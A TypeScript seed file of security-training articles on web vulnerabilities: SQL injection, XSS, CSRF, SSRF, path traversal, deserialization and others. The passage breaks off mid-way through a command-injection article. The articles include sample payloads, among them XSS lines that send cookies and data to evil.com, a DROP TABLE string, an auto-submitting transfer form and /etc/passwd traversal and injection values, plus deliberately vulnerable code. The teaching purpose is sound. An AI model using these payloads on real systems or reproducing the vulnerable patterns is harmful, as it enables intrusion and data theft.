/**
 * Detailed academy content per vulnerability: definition, types, examples, real-life cases, prevention.
 * Used by seed to populate AcademyArticle.
 */

export type AcademyArticle = { slug: string; title: string; category: string; difficulty: string; content: string };

export const academyArticles: AcademyArticle[] = [
  {
    slug: "sql-injection",
    title: "SQL Injection",
    category: "Injection",
    difficulty: "Easy",
    content: `# SQL Injection

## What is it?

**SQL Injection (SQLi)** is an injection attack where an attacker inserts or manipulates SQL code in application queries. The backend builds SQL statements by concatenating user input, so malicious input can change the query’s logic and access, modify, or delete data.

This documentation is for **defensive learning only**.

---

## How it works

1. The app takes user input (e.g. search box, login form).
2. The input is **concatenated** into a SQL string instead of using parameters.
3. The attacker sends special characters (\`, \`, \`--\`, \`OR 1=1\`) to break out of the string and inject new SQL.
4. The database runs the modified query (e.g. returns all rows, bypasses login, or runs \`UNION\` to leak data).

**Vulnerable example (Node/JS):**
\`\`\`javascript
// BAD: string concatenation
const query = "SELECT * FROM users WHERE name = '" + userInput + "'";
\`\`\`

**Safe example:**
\`\`\`javascript
// GOOD: parameterized query
const query = "SELECT * FROM users WHERE name = ?";
db.execute(query, [userInput]);
\`\`\`

---

## Types and variants

| Type | Description |
|------|-------------|
| **Classic / In-band** | Results of the injected query are returned in the same response (e.g. \`UNION SELECT\`). |
| **Error-based** | Attacker triggers DB errors that leak schema or data in error messages. |
| **Blind (boolean)** | No direct output; attacker infers truth from different page behavior (e.g. \`AND 1=1\` vs \`AND 1=0\`). |
| **Blind (time-based)** | Attacker uses \`SLEEP()\` or heavy queries to infer truth from response time. |
| **Second-order** | Input is stored and used in a query later (e.g. profile field used in report). |

**Common payloads (for learning only):**
- \`' OR '1'='1\` — break string, add always-true condition.
- \`'; DROP TABLE users; --\` — terminate statement, run another, comment rest.
- \`1' UNION SELECT username, password FROM admin--\` — union to leak other tables.

---

## Real-life examples

- **Sony Pictures (2011)** — SQLi used to extract ~1M user accounts (usernames, emails, passwords).
- **Equifax (2017)** — Apache Struts vulnerability (injection-related) contributed to one of the largest breaches (≈147M people).
- **British Airways (2018)** — Card skimming via injected script; SQLi and related flaws have been used in payment breaches.
- **Many CMS and forums** — Legacy systems that build queries from \`$_GET\`/\`$_POST\` without parameters are still found in the wild.

---

## Impact

- **Confidentiality:** Read entire DB (users, passwords, PII, internal data).
- **Integrity:** Change or delete data; create admin accounts.
- **Availability:** Run heavy queries or \`SHUTDOWN\` to cause outages.
- **Authentication bypass:** \`' OR '1'='1\` in login to log in without a password.

---

## How to prevent it

1. **Use parameterized queries / prepared statements** for every dynamic value (never concatenate user input into SQL).
2. **Use an ORM** (e.g. Prisma, TypeORM) that parameterizes by default; avoid raw concatenated SQL.
3. **Principle of least privilege:** DB user should only have needed rights (e.g. no \`DROP\` if not required).
4. **Input validation:** Whitelist allowed characters/length; reject invalid input.
5. **Avoid detailed error messages** in production; log errors server-side only.
6. **WAF / IDS:** Can help detect and block common SQLi patterns (defense in depth, not a replacement for secure code).

---

## Detection

- Static analysis (SAST) and code review for string concatenation in SQL.
- Dynamic testing (DAST) and manual testing with payloads in every input.
- Monitoring for unusual query patterns or errors from the DB layer.

---

## Related lab

[Practice SQL Injection in the lab](/rooms/sql-injection)
`,
  },
  {
    slug: "xss",
    title: "Cross-Site Scripting (XSS)",
    category: "Injection",
    difficulty: "Easy",
    content: `# Cross-Site Scripting (XSS)

## What is it?

**Cross-Site Scripting (XSS)** is an injection attack where an attacker injects client-side script (usually JavaScript) into a page so it runs in another user’s browser. The script runs in the context of the vulnerable site, so it can steal cookies, session tokens, keystrokes, or change page content.

This documentation is for **defensive learning only**.

---

## How it works

1. The app takes user input (URL parameter, form field, stored comment).
2. The input is **reflected or stored** and then **output into HTML** without encoding or sanitization.
3. The attacker sends script (e.g. \`<script>alert(1)</script>\` or \`<img src=x onerror="...">\`).
4. When a user loads the page, the browser runs the injected script with the site’s origin and cookies.

**Vulnerable example (reflected):**
\`\`\`html
<!-- BAD: raw reflection -->
<p>You searched for: <%= userInput %></p>
\`\`\`

**Safe example:**
\`\`\`html
<!-- GOOD: context-aware encoding -->
<p>You searched for: <%= encodeHTML(userInput) %></p>
\`\`\`

---

## Types and variants

| Type | Description |
|------|-------------|
| **Reflected XSS** | Payload is in the request (e.g. URL) and reflected in the response; victim must click a crafted link. |
| **Stored XSS** | Payload is saved (e.g. comment, profile) and shown to everyone who views that content. |
| **DOM-based XSS** | Vulnerability is in client-side JS that writes user-controlled data to the DOM; no server reflection. |

**Example payloads (for learning only):**
- \`<script>document.location='https://evil.com/?c='+document.cookie</script>\` — cookie theft.
- \`<img src=x onerror="fetch('/api/secret').then(r=>r.text()).then(d=>new Image().src='https://evil.com/?d='+d)">\` — exfiltrate data.
- \`"><script>alert(1)</script>\` — break out of an attribute and inject script.

---

## Real-life examples

- **British Airways (2018)** — Third-party script modified to skim payment data; XSS and script injection were part of the attack chain.
- **eBay (2014)** — Stored XSS in seller listings allowed script execution in buyers’ browsers.
- **Twitter (2010)** — “onmouseover” XSS worm spread via tweets.
- **MySpace (2005)** — “Samy” worm used XSS to add the worm author as friend to millions of users.

---

## Impact

- **Session hijacking:** Steal session cookies or tokens and impersonate the user.
- **Keylogging / phishing:** Capture keystrokes or replace page with a fake login.
- **Account takeover:** Combine with other flaws to change password or 2FA.
- **Defacement / malware:** Change visible content or redirect to malware.
- **Abuse of trust:** Script runs as the vulnerable site, so users trust it.

---

## How to prevent it

1. **Output encoding:** Encode all user-controlled data for the correct context (HTML, attribute, URL, JavaScript, CSS). Use a library (e.g. DOMPurify for HTML).
2. **Content Security Policy (CSP):** Restrict script sources; reduce impact of XSS (e.g. \`script-src 'self'\`).
3. **HttpOnly and Secure cookies:** Limit cookie access to HTTP(S) only and prevent JS access where possible.
4. **Input validation:** Whitelist allowed format/length; reject or sanitize the rest.
5. **Avoid \`innerHTML\` / \`document.write\`** with user input; use \`textContent\` or safe APIs.
6. **Stored XSS:** Sanitize or encode on output; never trust stored HTML from users.

---

## Detection

- Manual testing: inject \`<script>alert(1)</script>\` and variants in every input and reflected output.
- DAST / XSS scanners (e.g. Burp, ZAP) for reflected and stored XSS.
- CSP violation reports and monitoring for unexpected script sources.

---

## Related lab

[Practice XSS in the lab](/rooms/xss)
`,
  },
  {
    slug: "csrf",
    title: "Cross-Site Request Forgery (CSRF)",
    category: "Access Control",
    difficulty: "Medium",
    content: `# Cross-Site Request Forgery (CSRF)

## What is it?

**Cross-Site Request Forgery (CSRF)** is an attack where a malicious site triggers an unwanted request from the victim’s browser to a target site where the victim is logged in. The browser automatically sends cookies, so the target site treats the request as legitimate and performs the action (e.g. transfer, change email).

This documentation is for **defensive learning only**.

---

## How it works

1. The victim is **authenticated** on \`target.com\` (session cookie is set).
2. The victim visits **attacker.com**, which contains a form or script that submits a request to \`target.com\` (e.g. \`POST /transfer\`).
3. The browser sends the request **with the victim’s cookies** (same-origin policy allows the request; it only restricts reading cross-origin responses).
4. \`target.com\` sees a valid session and executes the action (e.g. money transfer).

**Vulnerable scenario:** Bank has \`POST /transfer\` that only checks the session cookie and has no CSRF token.

**Attack page on attacker.com:**
\`\`\`html
<form action="https://bank.com/transfer" method="POST">
  <input name="to" value="attacker-account" />
  <input name="amount" value="10000" />
</form>
<script>document.forms[0].submit();</script>
\`\`\`

---

## Types and variants

| Variant | Description |
|---------|-------------|
| **GET-based CSRF** | State change via GET (e.g. \`<img src="https://site.com/delete?id=1">\`); bad design, but still seen. |
| **POST form** | Hidden form that auto-submits; most classic CSRF. |
| **JSON / “simple” requests** | If the app accepts JSON with cookie auth and no custom header, attacker can use \`fetch\` with \`credentials: 'include'\`. |
| **SameSite bypass (older browsers)** | Before \`SameSite\` cookies, any cross-site request sent cookies. |

---

## Real-life examples

- **Netflix (2006)** — CSRF in “Add DVD to queue” allowed attackers to modify users’ queues.
- **YouTube (2008)** — CSRF allowed actions like adding videos to favorites or sending messages as the user.
- **ING (2008)** — CSRF in banking allowed unauthorized transfers (reported in research).
- **Many routers and IoT devices** — Default credentials + CSRF on admin actions have been exploited.

---

## Impact

- **Unauthorized state changes:** Transfer money, change email/password, add admin users.
- **Data modification or deletion:** Delete or alter content, settings, or accounts.
- **Account takeover:** Combined with other flaws (e.g. change email then reset password).

---

## How to prevent it

1. **CSRF tokens:** For every state-changing form or request, require a secret token that the server generates and validates. The token must be bound to the session and not guessable; attacker’s page cannot read it (same-origin policy).
2. **SameSite cookie attribute:** Set \`SameSite=Strict\` or \`SameSite=Lax\` on session cookies so the browser does not send them on cross-site requests (or only on safe top-level navigations with Lax).
3. **Custom request headers:** Require a header (e.g. \`X-CSRF-Token\` or \`X-Requested-With\`) that only your own front end sends; cross-origin pages cannot set it due to CORS.
4. **Double-submit cookie:** Server sets a cookie with a random value and also expects that value in the body or header; attacker cannot read the cookie to copy it.
5. **Re-authentication:** For sensitive actions (e.g. transfer, change email), require password or 2FA again.
6. **Avoid state-changing GET:** Use POST/PUT/DELETE for actions; do not change state on GET.

---

## Detection

- Manual testing: create a page on another origin that submits a form or \`fetch\` to your app with \`credentials: 'include'\`; if the action succeeds, CSRF is possible.
- Check that every state-changing endpoint requires a CSRF token or SameSite and that cookies are configured correctly.

---

## Related lab

[Practice CSRF in the lab](/rooms/csrf)
`,
  },
  {
    slug: "ssrf",
    title: "Server-Side Request Forgery (SSRF)",
    category: "Injection",
    difficulty: "Medium",
    content: `# Server-Side Request Forgery (SSRF)

## What is it?

**Server-Side Request Forgery (SSRF)** is a vulnerability where an attacker can make the **server** send HTTP (or other) requests to a destination chosen by the attacker. The server often has network access the user does not (e.g. internal services, cloud metadata, admin panels), so the attacker can probe or abuse internal systems and read sensitive data.

This documentation is for **defensive learning only**.

---

## How it works

1. The application takes a URL or host from the user (e.g. “fetch this URL,” “import from URL,” “webhook”).
2. The **server** performs the request without properly restricting the destination.
3. The attacker supplies a URL such as \`http://169.254.169.254/\` (cloud metadata), \`http://localhost/admin\`, or \`file:///etc/passwd\`.
4. The server requests that URL and may return the response to the attacker or leak it via error messages or out-of-band channels.

**Vulnerable example (Node):**
\`\`\`javascript
// BAD: user-controlled URL
const url = req.query.url; // attacker sends url=http://169.254.169.254/
const response = await fetch(url);
return response.text();
\`\`\`

**Safe approach:** Whitelist allowed hosts/schemes; block private IPs and metadata; use a proxy or outbound allow-list.

---

## Types and variants

| Variant | Description |
|---------|-------------|
| **Basic SSRF** | Server fetches a URL and returns the response to the client. |
| **Blind SSRF** | Server fetches a URL but the attacker does not see the response (e.g. webhook, log); impact via out-of-band or side effects. |
| **DNS rebinding** | Attacker controls DNS so that the same hostname resolves to a benign IP at check time and to an internal IP when the server actually connects. |
| **Protocol smuggling** | Using \`file://\`, \`gopher://\`, or other schemes to read files or trigger internal protocols. |

**Dangerous destinations:**
- \`http://169.254.169.254/\` — AWS, GCP, Azure metadata (credentials, config).
- \`http://localhost:6379\` — Redis; may run commands.
- \`http://[::1]:22\` — SSH on loopback.
- \`file:///etc/passwd\` — local file read (if supported).

---

## Real-life examples

- **Capital One (2019)** — SSRF against a misconfigured WAF allowed access to AWS metadata and led to extraction of ~100M customer records.
- **Uber (2016)** — SSRF allowed access to internal cloud metadata and key storage.
- **Facebook, Google, etc.** — Internal and bug-bounty SSRF findings to metadata and internal services.
- **Cloud providers** — Many breaches and research papers involve metadata endpoint access via SSRF.

---

## Impact

- **Cloud metadata:** Steal instance credentials, role keys, and config.
- **Internal services:** Attack Redis, Elasticsearch, admin panels, or other internal APIs.
- **Local file read:** With \`file://\` or similar, read server files.
- **Port scanning:** Enumerate internal hosts and ports.
- **Bypass firewall:** Server can reach networks the user cannot.

---

## How to prevent it

1. **Do not send requests to user-controlled URLs** when possible; use fixed endpoints or server-side mapping (e.g. “fetch from this known CDN”).
2. **Allow-list:** Only allow specific hosts, schemes, and ports; reject everything else.
3. **Block private and metadata IPs:** Deny \`127.0.0.0/8\`, \`10.0.0.0/8\`, \`169.254.169.254\`, \`::1\`, link-local, etc. Resolve the hostname and check the resolved IP, not only the input string.
4. **DNS rebinding:** Re-check the resolved IP right before connecting, or use a dedicated outbound service that enforces the allow-list.
5. **Disable dangerous protocols:** Block \`file://\`, \`gopher://\`, etc., if not needed.
6. **Network segmentation:** Limit what the app server can reach (e.g. no metadata, minimal internal access).

---

## Detection

- Manual testing: try \`url=http://169.254.169.254/\`, \`url=http://localhost/\`, and \`url=file:///etc/passwd\` in every parameter that might trigger a server-side request.
- SAST/DAST and code review for \`fetch(url)\` or similar with user input.

---

## Related lab

[Practice SSRF in the lab](/rooms/ssrf)
`,
  },
  {
    slug: "idor",
    title: "Insecure Direct Object Reference (IDOR)",
    category: "Access Control",
    difficulty: "Easy",
    content: `# Insecure Direct Object Reference (IDOR)

## What is it?

**Insecure Direct Object Reference (IDOR)** is an access-control flaw where the application exposes a **direct reference** to an internal object (e.g. database ID, filename, key) and does not check that the current user is allowed to access that object. By changing the ID (e.g. \`/user/123\` → \`/user/124\`), an attacker can access or modify another user’s data.

This documentation is for **defensive learning only**.

---

## How it works

1. The app uses **predictable** identifiers in URLs or requests: \`/api/order/1001\`, \`/profile?id=42\`, \`/documents/abc123.pdf\`.
2. The server **loads the resource by ID** but **does not verify** that the requester owns it or has permission.
3. The attacker changes the ID to another user’s and receives that user’s data or can modify it.

**Vulnerable example:**
\`\`\`javascript
// BAD: no authorization check
app.get('/api/user/:id', (req, res) => {
  const user = db.users.findById(req.params.id);
  return res.json(user); // any authenticated user can read any profile
});
\`\`\`

**Safe example:**
\`\`\`javascript
// GOOD: enforce ownership or role
app.get('/api/user/:id', (req, res) => {
  if (req.auth.userId !== req.params.id && !req.auth.isAdmin) {
    return res.status(403).json({ error: 'Forbidden' });
  }
  const user = db.users.findById(req.params.id);
  return res.json(user);
});
\`\`\`

---

## Types and variants

| Variant | Description |
|---------|-------------|
| **Read IDOR** | Attacker reads another user’s data (profile, orders, documents). |
| **Write IDOR** | Attacker updates or deletes another user’s data (e.g. change email, delete account). |
| **Mass assignment** | API accepts object IDs in the body; attacker adds IDs they do not own. |
| **Reference in parameter** | ID in query/path/body; same flaw, different location. |
| **Horizontal vs vertical** | Horizontal: access another user at same level. Vertical: access admin or higher-privilege resource. |

**Common patterns:**
- Sequential IDs: \`/order/1\`, \`/order/2\`.
- UUIDs: if guessable or leaked, same issue.
- Filenames: \`/download?file=report.pdf\` → \`file=../other-user/report.pdf\` (can overlap with path traversal).

---

## Real-life examples

- **Facebook (prior fixes)** — Researchers found IDORs that allowed reading private photos and data of other users by changing IDs.
- **GitHub (2018)** — Private repository disclosure via IDOR in GitHub Apps; allowed access to private repos.
- **Uber (2016)** — IDOR allowed drivers to see trip details of other drivers.
- **Healthcare and banking** — Many breach reports involve APIs that return patient or account data by changing an ID without proper authorization.

---

## Impact

- **Data breach:** Read PII, financial data, health records, private messages.
- **Privacy violation:** View another user’s profile, orders, or documents.
- **Integrity:** Change or delete another user’s data (e.g. email, address, content).
- **Compliance:** GDPR, HIPAA, PCI-DSS violations and legal risk.

---

## How to prevent it

1. **Authorization on every request:** For each resource, check “can this user (or role) access this object?” Do not rely on hiding IDs.
2. **Use indirect references:** Map a user-facing token (e.g. \`/order/abc-xzy\`) to the internal ID server-side; harder to enumerate.
3. **Avoid sequential IDs in URLs:** Prefer UUIDs or random tokens; still enforce authorization.
4. **Principle of least privilege:** Return only fields the user is allowed to see; filter in backend.
5. **Audit logging:** Log access to sensitive objects to detect abuse.
6. **Testing:** For every endpoint that takes an ID, test with another user’s ID while authenticated as a normal user.

---

## Detection

- Manual testing: create two users, get object IDs from one, call the API with those IDs as the other user.
- Automated tests: parameterize object IDs and assert 403 for unauthorized access.
- Code review: ensure every handler that loads by ID has an explicit authorization check.

---

## Related lab

[Practice IDOR in the lab](/rooms/idor)
`,
  },
  {
    slug: "path-traversal",
    title: "Path Traversal",
    category: "Injection",
    difficulty: "Easy",
    content: `# Path Traversal (Directory Traversal)

## What is it?

**Path traversal** (or **directory traversal**) is a vulnerability where an attacker can read or write files outside the intended directory by manipulating a file path (e.g. \`../\`) in user input. The application uses that input to build a filesystem path without validation, so \`../../../etc/passwd\` can read system files.

This documentation is for **defensive learning only**.

---

## How it works

1. The app takes a **filename or path** from the user (e.g. \`?file=report.pdf\`, \`/download/doc123\`).
2. The server **concatenates** it with a base directory: \`/var/www/uploads/ + userInput\`.
3. The attacker sends \`..\` segments: \`../../../etc/passwd\` or \`....//....//etc/passwd\` to bypass naive filters.
4. The server opens the resolved path and may return the file contents or leak them in errors.

**Vulnerable example (Node):**
\`\`\`javascript
// BAD: no validation of path
const file = req.query.file; // attacker: file=../../../etc/passwd
const path = require('path');
const fullPath = path.join('/var/www/uploads', file);
const content = require('fs').readFileSync(fullPath, 'utf8');
res.send(content);
\`\`\`

**Safe example:**
\`\`\`javascript
// GOOD: resolve and check path stays inside base
const base = path.resolve('/var/www/uploads');
const requested = path.resolve(path.join(base, req.query.file));
if (!requested.startsWith(base)) return res.status(400).send('Invalid path');
const content = fs.readFileSync(requested, 'utf8');
res.send(content);
\`\`\`

---

## Types and variants

| Variant | Description |
|---------|-------------|
| **Read** | Attacker reads arbitrary files (config, keys, source, /etc/passwd). |
| **Write** | If the app writes files from user input, attacker may overwrite critical files (e.g. .htaccess, config). |
| **Null-byte injection** | Old systems: \`file=../../../etc/passwd%00.pdf\` to truncate after null. |
| **Encoding bypass** | \`....//\`, \`%2e%2e%2f\`, \`..%252f\` to evade simple \`../\` filters. |

**Common payloads (for learning only):**
- \`../../../etc/passwd\`
- \`....//....//etc/passwd\`
- \`..%2f..%2f..%2fetc%2fpasswd\`
- \`file=flag.txt\` (if flag is in web root)

---

## Real-life examples

- **Apache HTTP Server (CVE-2021-41773)** — Path traversal in URL normalization allowed reading arbitrary files.
- **WordPress plugins** — Multiple plugins had path traversal in file download features.
- **VMware, Citrix** — Various path traversal CVEs in management interfaces.
- **Many file-sharing and backup apps** — Unvalidated \`file\` or \`path\` parameters leading to arbitrary read.

---

## Impact

- **Confidentiality:** Read config files, API keys, source code, passwords, TLS keys.
- **Integrity:** Overwrite files if write is possible (e.g. log injection, config change).
- **Availability:** Read large files or trigger errors to cause DoS.
- **Pivot:** Read SSH keys or cloud metadata to move laterally.

---

## How to prevent it

1. **Avoid user-controlled paths when possible:** Use fixed IDs (e.g. UUID) and map them to files in a controlled directory.
2. **Validate and sanitize:** Reject \`..\`, absolute paths, and control characters; use an allow-list of allowed characters.
3. **Resolve and contain:** Use \`path.resolve()\` and ensure the result \`startsWith(base)\`; use \`realpath\` if needed.
4. **Principle of least privilege:** Run the app with minimal filesystem permissions; do not run as root.
5. **Block null bytes** and unusual encodings if you must accept filenames.
6. **Store files outside web root** or in object storage with no direct path mapping.

---

## Detection

- Manual testing: try \`../\`, \`....//\`, encoded variants, and \`file=flag.txt\` in every file/path parameter.
- SAST/DAST and code review for \`readFile\`/\`writeFile\` with user input.

---

## Related lab

[Practice Path Traversal in the lab](/rooms/path-traversal)
`,
  },
  {
    slug: "crypto-failures",
    title: "Cryptographic Failures",
    category: "Cryptography",
    difficulty: "Medium",
    content: `# Cryptographic Failures

## What is it?

**Cryptographic failures** (OWASP A02) are vulnerabilities where sensitive data is exposed or weakened because of **missing encryption**, **weak algorithms**, **poor key management**, or **misuse of crypto**. Examples: storing passwords with MD5, using DES or RC4, transmitting secrets over HTTP, or leaking keys in errors.

This documentation is for **defensive learning only**.

---

## How it works

1. The app **hashes** passwords with a weak algorithm (MD5, SHA1 without salt) or **encrypts** data with a broken cipher (DES, RC4, ECB mode).
2. Attacker obtains hashes (e.g. from a breach) and **cracks** them (rainbow tables, GPU) or **collides** (MD5/SHA1).
3. Or the app **verifies** a token by comparing hashes; attacker crafts input that produces the same hash (collision) or guesses weak secrets.
4. Or data is sent **in cleartext** (HTTP, unencrypted DB) and is intercepted.

**Vulnerable example:**
\`\`\`javascript
// BAD: MD5 for "verification"
const crypto = require('crypto');
const token = req.query.token;
const expected = crypto.createHash('md5').update(secretFlag).digest('hex');
if (token === expected) return res.json({ flag: secretFlag });
\`\`\`

**Safe approach:** Use **password hashing** (e.g. Argon2, bcrypt, scrypt) for passwords; use **HMAC** or **AEAD** for integrity/confidentiality; never use MD5/SHA1 for security-sensitive verification.

---

## Types and variants

| Issue | Description |
|-------|-------------|
| **Weak hashing** | MD5, SHA1 for passwords or integrity; no salt or weak salt. |
| **Weak ciphers** | DES, 3DES, RC4, ECB mode; predictable IVs. |
| **No encryption** | PII or secrets over HTTP or stored in plaintext. |
| **Key management** | Hardcoded keys, keys in repos, keys in logs or errors. |
| **Collision** | MD5/SHA1 collision to forge certificates or tokens. |

**Real-world crypto flaws:**
- **MD5:** Collision attacks (e.g. rogue CA); never use for security.
- **SHA1:** Collision demonstrated; avoid for new systems.
- **ECB mode:** Same plaintext → same ciphertext; use CBC/CTR/GCM with proper IV/nonce.
- **No salt:** Same password → same hash; enables rainbow tables.

---

## Real-life examples

- **LinkedIn (2012)** — 6.5M password hashes (SHA1, no salt) leaked and cracked.
- **Adobe (2013)** — Millions of passwords stored with weak encryption and poor key management; easily decrypted.
- **Heartbleed (2014)** — OpenSSL bug leaked TLS private keys and session data from memory.
- **Many IoT and legacy systems** — Default or hardcoded keys; weak or no TLS; MD5/SHA1 for “security.”

---

## Impact

- **Password compromise:** Weak hashes cracked; account takeover.
- **Data breach:** Cleartext or weakly encrypted data exposed.
- **Impersonation:** Forged tokens or certificates via collision or key theft.
- **Compliance:** PCI-DSS, HIPAA, GDPR require strong crypto and key management.

---

## How to prevent it

1. **Passwords:** Use Argon2, bcrypt, or scrypt with a per-user salt; never MD5/SHA1 for passwords.
2. **Encryption:** Use AES-GCM or other AEAD; avoid ECB; use unique IV/nonce per encryption.
3. **TLS:** Enforce TLS 1.2+; disable weak ciphers; use HSTS and secure cookies.
4. **Key management:** Keys in HSM or secure vault; rotate; never hardcode or commit.
5. **Deprecate weak algorithms:** Remove MD5/SHA1/DES/RC4 from security-sensitive code.
6. **Don’t roll your own crypto:** Use well-reviewed libraries and standard protocols.

---

## Detection

- Code review and SAST for MD5/SHA1/DES/RC4, hardcoded keys, and plaintext storage.
- Configuration review for TLS versions and cipher suites.
- Penetration testing: attempt to crack hashes or intercept traffic.

---

## Related lab

[Practice Cryptographic Failures in the lab](/rooms/crypto-failures)
`,
  },
  {
    slug: "security-misconfig",
    title: "Security Misconfiguration",
    category: "Configuration",
    difficulty: "Easy",
    content: `# Security Misconfiguration

## What is it?

**Security misconfiguration** (OWASP A05) is when applications, servers, or cloud services are deployed with **insecure defaults**, **unnecessary features enabled**, **missing hardening**, or **exposed sensitive data**. Examples: default credentials, debug endpoints in production, verbose errors, open admin panels, or backup files left on the server.

This documentation is for **defensive learning only**.

---

## How it works

1. **Default credentials** or weak passwords are left on devices or admin panels.
2. **Debug or diagnostic endpoints** (e.g. \`/debug\`, \`/trace\`, \`/actuator\`) are enabled in production and leak info or allow actions.
3. **Error pages** show stack traces, paths, or environment details.
4. **Backup or config files** (e.g. \`.bak\`, \`web.config.bak\`, \`.env\`) are under the web root and downloadable.
5. **Unnecessary services** (e.g. directory listing, old PHP version) increase attack surface.

**Vulnerable examples:**
- \`/debug\` returns environment variables or internal state.
- \`/backups/db.sql\` or \`/backups/flag.txt\` is readable by anyone.
- \`/api/health\` or \`/actuator\` exposes internal endpoints or shutdown.

---

## Types and variants

| Variant | Description |
|---------|-------------|
| **Default credentials** | Admin/admin, root/root, or vendor defaults never changed. |
| **Debug endpoints** | \`/debug\`, \`/trace\`, \`/actuator\`, \`/phpinfo\` in production. |
| **Verbose errors** | Stack traces, DB errors, or paths in production responses. |
| **Unnecessary features** | Directory listing, PUT/DELETE enabled, old modules. |
| **Exposed files** | Backup, config, or source files under web root. |
| **Insecure headers** | Missing CSP, X-Frame-Options, or HSTS. |

---

## Real-life examples

- **Equifax (2017)** — Apache Struts instance not patched; misconfiguration and missing updates contributed to the breach.
- **Thousands of IoT devices** — Default telnet/SSH credentials (admin/admin) used by botnets.
- **AWS S3 buckets** — Misconfigured permissions (public read) leading to massive data exposure.
- **Kubernetes** — Default dashboards and API servers exposed without auth; crypto-mining and data theft.

---

## Impact

- **Data breach:** Exposed backups, configs, or DB dumps contain PII and secrets.
- **Takeover:** Default or weak credentials allow full admin access.
- **Information disclosure:** Debug and error pages reveal architecture and versions.
- **Lateral movement:** Leaked credentials or configs used to pivot to other systems.

---

## How to prevent it

1. **Hardening:** Follow security guides for OS, web server, framework, and cloud; disable unneeded features.
2. **No defaults in production:** Change all default passwords; remove or protect debug/diagnostic endpoints.
3. **Least privilege:** Run with minimal permissions; restrict network and filesystem access.
4. **Secure config:** No secrets in config files in repos; use env or secret managers.
5. **Error handling:** Generic messages in production; log details server-side only.
6. **Automation:** Use IaC (Terraform, Ansible) and CI checks to enforce secure defaults and detect drift.

---

## Detection

- Manual testing: check \`/debug\`, \`/backups\`, \`/actuator\`, \`/.env\`, \`/phpinfo.php\`, and common backup extensions.
- Automated scanners (e.g. Nikto, OWASP ZAP) for known misconfigurations and default paths.
- Configuration review and compliance checks (CIS benchmarks, cloud security posture).

---

## Related lab

[Practice Security Misconfiguration in the lab](/rooms/security-misconfig)
`,
  },
  {
    slug: "deserialization",
    title: "Insecure Deserialization",
    category: "Injection",
    difficulty: "Hard",
    content: `# Insecure Deserialization

## What is it?

**Insecure deserialization** (OWASP A08) is a vulnerability where the application **deserializes** (unpickles, unmarshals) data from an untrusted source without validation. Attackers craft malicious serialized objects that, when deserialized, execute code, overwrite attributes, or trigger dangerous methods (e.g. \`__reduce__\`, \`readObject\`), leading to remote code execution (RCE) or privilege escalation.

This documentation is for **defensive learning only**.

---

## How it works

1. The app **accepts** serialized data (e.g. from cookie, body, or message queue) and passes it to a deserializer (e.g. \`pickle.loads\`, \`ObjectInputStream.readObject\`, \`unserialize()\`).
2. The deserializer **reconstructs objects** and may call \`__init__\`, \`__reduce__\`, \`readObject\`, or similar hooks.
3. The attacker **crafts** a payload that, when deserialized, runs arbitrary code or modifies critical attributes.
4. The server deserializes the payload and executes the attacker’s logic in the application context.

**Vulnerable example (Python pickle):**
\`\`\`python
# BAD: deserializing user input
import pickle
data = request.get_data()  # attacker-controlled
obj = pickle.loads(data)   # RCE if payload has __reduce__
\`\`\`

**Safe approach:** Do not deserialize untrusted data with pickle, Java \`ObjectInputStream\`, or PHP \`unserialize()\`. Use safe formats (e.g. JSON) and validate all fields; avoid “magic” methods that run during deserialization.

---

## Types and variants

| Environment | Mechanism |
|-------------|-----------|
| **Python pickle** | \`__reduce__\`, \`__setstate__\` can run arbitrary code. |
| **Java** | \`readObject\`, \`readResolve\`, \`ObjectInputStream\` with gadget chains (e.g. Commons Collections). |
| **PHP** | \`unserialize()\` with \`__wakeup\`, \`__destruct\`, \`__get\` and other magic methods. |
| **Node.js** | \`eval\`-based or \`constructor\`/prototype pollution via \`JSON.parse\` + assignment (different from classic deser but related). |
| **.NET** | \`ObjectStateFormatter\`, \`BinaryFormatter\` with dangerous types. |

**Concepts:**
- **Gadget chain:** A sequence of classes/methods in the classpath that, when deserialized, leads to RCE.
- **Magic methods:** Language hooks (\`__reduce__\`, \`readObject\`) invoked during deserialization.

---

## Real-life examples

- **Apache Struts (2017)** — Deserialization vulnerability in Struts led to Equifax breach (CVE-2017-5638).
- **Java applications** — Many RCEs via \`ObjectInputStream\` and libraries (Commons Collections, Spring, etc.).
- **PHP applications** — \`unserialize()\` on user input leading to object injection and RCE.
- **Ruby (YAML)** — Unsafe YAML loading (\`YAML.load\`) executing arbitrary code.

---

## Impact

- **Remote code execution (RCE):** Attacker runs commands on the server.
- **Privilege escalation:** Execute code as the app user or root.
- **Data breach:** Access DB, files, or environment.
- **Pivot:** Use server to attack internal networks.

---

## How to prevent it

1. **Do not deserialize untrusted data** with pickle, Java \`ObjectInputStream\`, PHP \`unserialize()\`, or similar.
2. **Use safe formats:** JSON, XML (with safe parser), or protobuf; validate and map to plain DTOs.
3. **Integrity:** If you must use serialization, sign or MAC the payload and verify before deserializing; still prefer safe formats.
4. **Minimize gadget surface:** Remove unnecessary libraries; keep dependencies updated; use JEP 290 (Java) to filter incoming streams.
5. **Code review:** Search for \`pickle.loads\`, \`readObject\`, \`unserialize\` on user input.

---

## Detection

- SAST and code review for deserialization of user-controlled or external data.
- DAST: send crafted serialized payloads (e.g. ysoserial) and observe behavior or errors.
- Runtime: monitor for suspicious classes or methods invoked during deserialization.

---

## Related lab

[Practice Insecure Deserialization in the lab](/rooms/deserialization)
`,
  },
  {
    slug: "command-injection",
    title: "Command Injection",
    category: "Injection",
    difficulty: "Medium",
    content: `# Command Injection (OS Command Injection)

## What is it?

**Command injection** (or **OS command injection**) is a vulnerability where an attacker can **execute arbitrary operating system commands** on the server because the application builds a command string from user input and passes it to a shell (e.g. \`exec\`, \`system\`, \`eval\`, \`child_process.exec\`). By injecting \`;\`, \`|\`, \`&&\`, or newlines, the attacker runs their own commands (e.g. \`cat /etc/passwd\`, \`id\`).

This documentation is for **defensive learning only**.

---

## How it works

1. The app takes user input (e.g. hostname, filename, search term) and **concatenates** it into a shell command.
2. The command is executed via \`exec()\`, \`system()\`, \`eval()\`, or \`child_process.exec\`.
3. The attacker sends **shell metacharacters**: \`;\`, \`|\`, \`&&\`, \`\`\`, \`$()\`, newline.
4. The shell interprets the rest as a new command (e.g. \`; cat flag.txt\`).

**Vulnerable example (Node):**
\`\`\`javascript
// BAD: user input in shell command
const { exec } = require('child_process');
const cmd = req.query.cmd;  // attacker: cmd=; cat /etc/passwd
exec('ping -c 1 ' + cmd, (err, stdout) => res.send(stdout));
\`\`\`

**Safe example:**
\`\`\`javascript
// GOOD: no shell; use execFile with array of arguments
const { execFile } = require('child_process');
const host = req.query.host;  // validate: allow-list hostname format only
